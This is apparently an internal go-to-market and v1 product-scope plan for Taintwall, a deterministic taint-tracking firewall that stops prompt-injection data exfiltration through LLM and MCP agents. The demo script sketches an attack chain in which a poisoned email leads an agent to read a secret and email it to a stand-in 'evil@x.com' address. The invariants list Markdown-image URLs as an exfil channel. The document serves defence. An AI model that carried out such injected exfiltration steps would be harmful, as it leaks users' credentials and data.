# GTM Strategy & v1 Product Scope — Taintwall

*Owner: `product-manager` | Inputs: `market-researcher`, `gtm-marketer`, `charter.md`, `RFC-001`, `IFC-001`*
*Status: **Draft for `systems-architect`, `ai-security-researcher` & Founder Review** | Date: Dec 2026*

---

## 1. Pitch & Positioning (Locked)

### Hero Pitch (1-Sentence — README / Show HN / Above the Fold)
> **Taintwall** is a single-binary Go firewall for production LLM + MCP agents that deterministically stops prompt-injection data exfiltration—without touching your agent code or putting an LLM judge in the hot path.

### 30-Second Buyer Pitch (VP Eng / CTO / Head of Sec)
> Enterprise InfoSec is blocking your agent deals because one poisoned email or web page can trick an LLM into exfiltrating customer secrets through MCP tools. Taintwall drops in front of your LLM and Remote MCP traffic via 1 env var—zero SDK rewrites, `<2ms` overhead. It tracks deterministic data taint across turns, virtualizes secrets into opaque wire handles (`«sec:h1»`) so the LLM never sees raw credentials, and enforces dual blocking (denying the MCP call *and* stripping the tool from the next LLM turn) with a causal audit graph your buyer's security team can verify.

### Positioning Guardrails (Avoid Red Ocean → Own Our Category)

| Never Say (Crowded / Weak) | Own Instead (Sharp / Defensible) | Why |
|---|---|---|
| "Enterprise MCP Gateway" | **Deterministic Taint Firewall for Production Agents** | Avoids head-on collision with F5/Zenity (\$700M) & Runlayer (\$42M) |
| "Shadow AI Discovery" | **Zero-Rewrite Information-Flow Control (IFC)** | We protect custom prod agents, not employee laptops |
| "Prompt Injection Guardrail / AI WAF" | **Wire-Level Opaque Handle Virtualization (`«sec:h1»`)** | Probabilistic classifiers fail; structural IFC + virtualization cannot be prompt-injected |
| "MCP Scanner" | **Dual Enforcement (MCP Block + LLM `tools[]` Strip)** | Runtime enforcement + SHA-256 rug-pull pinning, not static checklists |
| "Enterprise Security Platform" | **1 Static Go Binary, 1 Env Var (`<2ms` p95)** | Instant developer trust; zero infra bloat |

### 60-Second Demo Script (Live Terminal / Video)

```text
00–10s  $ taintwall observe               # Live agent traffic passes through untouched; SHA-256 tool hashes recorded
10–20s  $ taintwall propose               # Auto-generates pinned YAML + Preset Impact Preview:
                                          #   "Medium preset: 0 benign calls blocked, 2 would need approval"
20–30s  $ taintwall serve --mode enforce --preset medium
30–50s  [Replay Attack Chain]
          1. gmail_read(id=99) [poisoned]  ──▶ Session: Clean → Tainted(untrusted)
          2. read_secret("prod_db_key")    ──▶ Wire replaces value with «sec:h1»; Session: Tainted+Sensitive
          3. send_email(to="evil@x.com")   ──▶ MCP returns -32001 POLICY_DENIED (<1ms)
                                               AND send_email/fetch_url stripped from next LLM tools[]
50–60s  $ taintwall audit --last          # Prints ASCII Causal Decision-Reason Tree (D1 + D2 → LETHAL_TRIFECTA)
```

---

## 2. Target Companies, Pricing & Route Plan

### ICP Matrix

| Tier | Profile | Stack | Champion → Buyer | Sales Cycle | Urgent Trigger |
|---|---|---|---|---|---|
| **Tier 1 (Primary Wedge)** | **B2B AI-Native SaaS / Vertical Agent Startups** (Series A–C, 20–250 eng: CX/Support, Legal, RevOps/CRM, FinOps, DevOps agents) | LangGraph, OpenAI/Anthropic SDKs, PydanticAI + Remote MCP HTTP/SSE on AWS/GCP/K8s | Staff AI Platform Eng → VP Eng / CTO / Head of Sec | **1–3 weeks** | Enterprise prospects blocking deals in InfoSec / pen-test over indirect prompt injection & cross-tenant exfil |
| **Tier 2 (Fast-Follow)** | **Mid-Market Regulated Tech** (250–2,000 emp: FinTech, HealthTech) running internal ops / SRE agents | Custom agents + Vault / AWS / GCP Secrets Manager + internal MCP | AppSec Lead → CISO / VP Infra | **4–8 weeks** | AppSec blocking staging→prod launch; need deterministic SOC2 / HIPAA / PCI audit proof |
| **Anti-ICP (Ignore in v1)** | **Fortune 500 CISOs** policing employee Cursor / Claude Desktop seats & Shadow SaaS AI | Local IDE `stdio`, MDM endpoints | Enterprise IAM / CISO | 6–12 months | Owned by F5/Zenity, Runlayer, Mintive, PANW Prisma AIRS, Snyk/Invariant |

### Launch Gate & Route-to-Market Plan

```text
Slices 1–3 (Private Pilots)         Slice 4 Gate (Public Launch)          Months 3–6 (Monetize)
┌───────────────────────────┐       ┌───────────────────────────────┐     ┌──────────────────────────────┐
│ 15–20 Tier 1 Design       │──────▶│ Public Show HN + OSS Launch   │────▶│ Prod-Ops & Compliance Sprint │
│ Partners running observe  │  GATE │ • Opaque Handles («sec:h1»)   │     │ • Mode B Vault/AWS/GCP       │
│ + propose pilots          │  MUST │ • Real AgentDojo + MCPTox     │     │ • Slack/Webhook Approvals    │
│                           │  PASS │   benchmarks (no guesses)     │     │ • Ed25519 Signed Audit Packs │
│ NO public hype yet        │       │ • 2-line Framework Recipes    │     │                              │
└───────────────────────────┘       └───────────────────────────────┘     └──────────────────────────────┘
                                     Target (Day 90): 100 OSS users        Target (Mo 6): 10 paying cos
```

- **Strict Launch Gate:** Hold public Show HN until **Slice 4** ships both **Opaque Handle Virtualization (`«sec:h1»`)** and **reproducible measured AgentDojo + MCPTox benchmarks** (never publish unmeasured block/FPR estimates).
- **Days 1–90 (Goal: 100 active OSS users):** 15–20 private design-partner teardowns during Slices 1–3 → Slice 4 Show HN benchmark shockwave + 2-line quickstart recipes (OpenAI, Anthropic, LangGraph, FastMCP).
- **Months 3–6 (Goal: First 10 paying customers):** Convert 3–4 design partners to Team/Pro + capture inbound via downloadable *"Enterprise Agent Security Evidence Pack"* (Ed25519 signed audit graphs + pen-test summary).

### Open-Core Packaging & Pricing

> **Trust Principle:** Never paywall core security correctness. Every security invariant ships free in Apache 2.0 OSS; paid tiers monetize production operations, credential infrastructure, and compliance proof.

| Tier | Price | Included Capabilities |
|---|---|---|
| **OSS Core** (Apache 2.0) | **\$0** | Single static Go binary, LLM + Remote MCP reverse proxy, `serve` / `observe` / `propose` / `audit` / `demo` / `bench`, SHA-256 tool pinning, 4-state Taint DAG, Easy/Medium/Hard `cel-go` presets, Dual Enforcement, Opaque Handle Virtualization (`«sec:h1»`), local SQLite audit DB, Mode A auth passthrough, Mode B `gw_tok` interface (local/env backend), CLI/webhook approval hook |
| **Team / Pro** (Self-serve Stripe) | **\$499–\$999/mo** | Mode B **Vault / AWS / GCP Secrets Manager** Credential Brokering, Out-of-Band **Slack / PagerDuty / Webhook** Approval UI, **Ed25519 Signed Audit Graphs** (Postgres / S3 / OTel export), Fleet Tool-Drift & Rug-Pull Alerts |
| **Enterprise** (Annual) | **\$24k–\$48k/yr** | Multi-node **Redis** session/DAG sync, SSO/RBAC console, SOC2/HIPAA/PCI compliance packs, air-gapped deployment & SLA |

---

## 3. v1 Product Design Scope (Architecture & R&D Review)

*Scope sized strictly for a **1-person founder + AI agents** shipping Slices 1–4 cleanly.*

### A. CLI Surface (6 Commands — All in 1 Static Go Binary)

| Command | Purpose | Slice |
|---|---|---|
| `taintwall serve` | Run proxy (`--mode observe\|enforce`, `--preset easy\|medium\|hard`, `--config taintwall.yaml`) | Slice 1–3 |
| `taintwall observe` | Zero-block recording shortcut; captures tool schemas (SHA-256), call graphs, and observed labels into SQLite | Slice 2 |
| `taintwall propose` | Outputs least-privilege `taintwall.yaml` (pinned SHA-256 hashes + inferred source/sink classes) **plus Preset Impact Preview** (replays observed traces to show exact counts: *"0 benign blocked, 2 would need approval"*) | Slice 2–3 |
| `taintwall audit` | Inspects Decision-Reason Graphs: `--last`, `--session <id>`, `--json`, renders readable **ASCII causal tree** | Slice 3 |
| `taintwall demo` | `<10s` **zero-API-key** local mock LLM + MCP playground running the full 60s Lethal Trifecta + `«sec:h1»` walkthrough | Slice 4 |
| `taintwall bench` | Reproducible `make bench` harness executing **AgentDojo + MCPTox** exfil suites against deterministic taint vs. regex & LLM-judge baselines | Slice 4 |

### B. Protocol & Correlation Contract

| Surface | v1 Scope |
|---|---|
| **LLM Ingress** | OpenAI `/v1/chat/completions` + Anthropic `/v1/messages` (non-streaming JSON & SSE streaming with `FlushInterval: -1`, tool-call teeing, and `tools[]` rewriting) |
| **MCP Ingress** | Remote MCP over Streamable HTTP / SSE (JSON-RPC 2.0 `tools/list`, `tools/call`, structured `-32001 POLICY_DENIED` responses) |
| **Session Correlation** | 1. Mode A URL path prefix `/s/<sid>/llm/<provider>/...` & `/s/<sid>/mcp/<server>` (default zero-SDK-change path)<br>2. Mode A explicit headers `X-Session-ID` + `X-Agent-ID`<br>3. Mode B signed `Authorization: Bearer gw_tok.<jwt>` (pluggable `CredentialBroker` interface; local/env backend in OSS v1, Vault/AWS/GCP in Team/Pro) |
| **Missing `session_id`** | `Easy`/`Medium`: fallback `(agent_id + remote_ip)` rolling window + audit warn; `Hard`: fail-closed `HTTP 400` |

### C. Core Security Invariants (Non-Negotiable)

| # | Invariant | Spec Reference |
|---|---|---|
| 1 | **Lethal Trifecta Block:** `Tainted+Sensitive × {external-egress, destructive}` → `DENY + STRIP` across **all** presets (`Easy`, `Medium`, `Hard`) | IFC-001 §4 |
| 2 | **Dual Enforcement:** Single atomic `(session_state, preset, policy_version)` snapshot drives both MCP hard-block (`-32001`) and LLM `tools[]` stripping | IFC-001 §3, RFC-001 §4 |
| 3 | **Zero LLM in Graph / Hot Path:** 100% deterministic DAG, monotonic lattice join ($\sqcup$), secret-pattern auto-promotion (`AKIA…`, JWT, private keys), and `cel-go` evaluation (`<2.0ms` p95 proxy overhead) | Charter §3, RFC-001 §5 |
| 4 | **Fail-Closed in `enforce` Mode:** Malformed JSON, unpinned or mutated SHA-256 tool schema (rug pull), CEL panic/error, or `Hard` missing `session_id` never silently `ALLOW` | RFC-001 §5 |
| 5 | **Out-of-Band Approvals Only:** Single-use, canonical-args-hashed, TTL-expiring approvals (CLI/webhook stub in v1); never downgrade `session_state` to `Clean` | IFC-001 §6 |
| 6 | **No Silent Exfil Channels:** All outbound fetchers (`fetch_url`, `web_search`) classified `external-egress`; external Markdown image URLs (`![](https://...)`) stripped from LLM responses when `Sensitive`; multi-class tools (`bash_exec`) take `max(action)` | IFC-001 §2, §6 |
| 7 | **Wire-Level Opaque Handles (`«sec:h1»`):** Sensitive values replaced with handles before entering LLM context and dereferenced on the wire only for policy-allowed sinks (Slice 4) | Charter §2, RFC-001 §4 |

### D. Developer Conversion UX (5 v1 Must-Haves)
1. **`taintwall demo`** runs locally in `<10s` with zero API keys or external dependencies.
2. **`observe` → `propose`** outputs a concrete **Preset Impact Preview** before the developer turns on `enforce`.
3. **`taintwall audit --last`** prints a clean ASCII causal tree (plus `--json` for CI/SIEM piping).
4. **2-Line Copy-Paste Quickstart Recipes** verified in CI for: OpenAI SDK, Anthropic SDK, LangGraph, and Remote MCP HTTP/SSE (FastMCP).
5. **Reproducible `make bench` (`taintwall bench`)** publishing measured AgentDojo + MCPTox block rates, benign FPR, and p95 latency vs. regex & LLM-judge baselines.

### E. Explicit Out of Scope for v1 (Ruthless Cuts)

| Cut Feature | Reason | Target Phase |
|---|---|---|
| MITM / Forward Proxy / Root CA | High enterprise cert/pinning friction; violates 1-env-var wedge | v2+ (if demanded) |
| Local IDE `stdio` enforcement (Cursor/Claude Desktop) | Anti-ICP lane + ambient local `bash` bypasses | v1.5+ / Never |
| LLM-as-a-Judge in hot path | Breaks `<2ms` latency & deterministic trust story | v2 (optional Tier 3) |
| Web UI / Admin Console / SSO / RBAC / SCIM / SIEM | Heavy frontend/enterprise maintenance for 1-person team | Months 3–6+ (Pro/Ent) |
| Vault / AWS / GCP Secrets Manager adapters & Slack bot | Monetized prod-ops layer; keep clean interfaces in v1 only | Months 3–6 (Team/Pro) |
| Redis / Multi-node cluster DAG sync | Single-node in-memory `sync.RWMutex` DAG sufficient for v1 | Enterprise (v2) |
| Extra LLM wire adapters (Bedrock, Vertex, Gemini, Responses API*) | Keep v1 focused on OpenAI Chat Completions + Anthropic Messages | Post-v1 *(see Q4 below)* |

---

## 4. Measurable v1 Success Criteria

| Dimension | Target Gate |
|---|---|
| **Latency** | `< 2.0 ms` p95 proxy overhead on LLM & MCP hot paths; zero SSE stream corruption |
| **Security** | 100% deterministic block on Lethal Trifecta & MCP rug-pull tests; measured AgentDojo/MCPTox exfil block rate & benign FPR verified in Slice 4 |
| **Onboarding** | `< 10s` `taintwall demo`; `< 2 min` from `brew/curl` install to first `observe → propose` config |
| **Traction** | 15–20 Tier 1 design-partner `observe` pilots (Slices 1–3) → **100 active OSS users** by Day 90 → **10 paying customers** by Month 6 |

---

## 5. Open Questions & Decisions Needed

### For `systems-architect` (RFC-001 Alignment)
1. **Streaming Markdown Image Stripping (IFC-001 BLOCKER):** How should `internal/protocol/llm` detect and strip `![...](https://...)` split across SSE chunks when `Sensitive` without stalling streaming or breaking the `<2ms` p95 budget?
2. **`propose` Impact Preview Storage:** Confirm recording lightweight observed call traces in SQLite during `observe` so `taintwall propose` can replay them against Easy/Medium/Hard CEL presets offline.
3. **Slice 4 Mode B Split:** Confirm building the `CredentialBroker` interface + local/env `gw_tok` backend in OSS Slice 4 while deferring Vault/AWS/GCP adapters to the Months 3–6 Team/Pro sprint.
4. **OpenAI `/v1/responses` API:** Many 2026 OpenAI Agents SDK / LangGraph setups default to `/v1/responses` alongside `/v1/chat/completions`. Should Slice 1 support `/v1/responses` or strictly defer it?
5. **Sub-Agent / Memory Taint Propagation Wire Contract (IFC-001 BLOCKER):** Confirm the zero-SDK-change URL/header pattern (e.g., `/s/<parent_sid>:<child_sid>/...`) for inheriting `parent.state` across sub-agents.

### For `ai-security-researcher` (Slice 4 R&D)
6. **Opaque Handle (`«sec:h1»`) Edge Cases:** Validate JSON escaping, partial-string/substring transforms, handle-probing attacks, and secret-scanner FP rates before Slice 4 coding starts.
7. **Benchmark Methodology Integrity:** Lock exact AgentDojo + MCPTox task subsets and baseline configs (regex DLP + LLM-judge) so public Show HN results survive adversarial peer review.

### Decisions Needed from Founder
- [ ] **Brand & CLI Name:** Confirm `Taintwall` / `taintwall`.
- [ ] **ICP & Launch Gate:** Approve Tier 1 B2B AI-SaaS wedge and holding Show HN until Slice 4 (`«sec:h1»` + real benchmarks).
- [ ] **Open-Core Pricing:** Approve OSS Apache 2.0 security invariants + Team/Pro (\$499–\$999/mo) + Enterprise (\$24k–\$48k/yr).
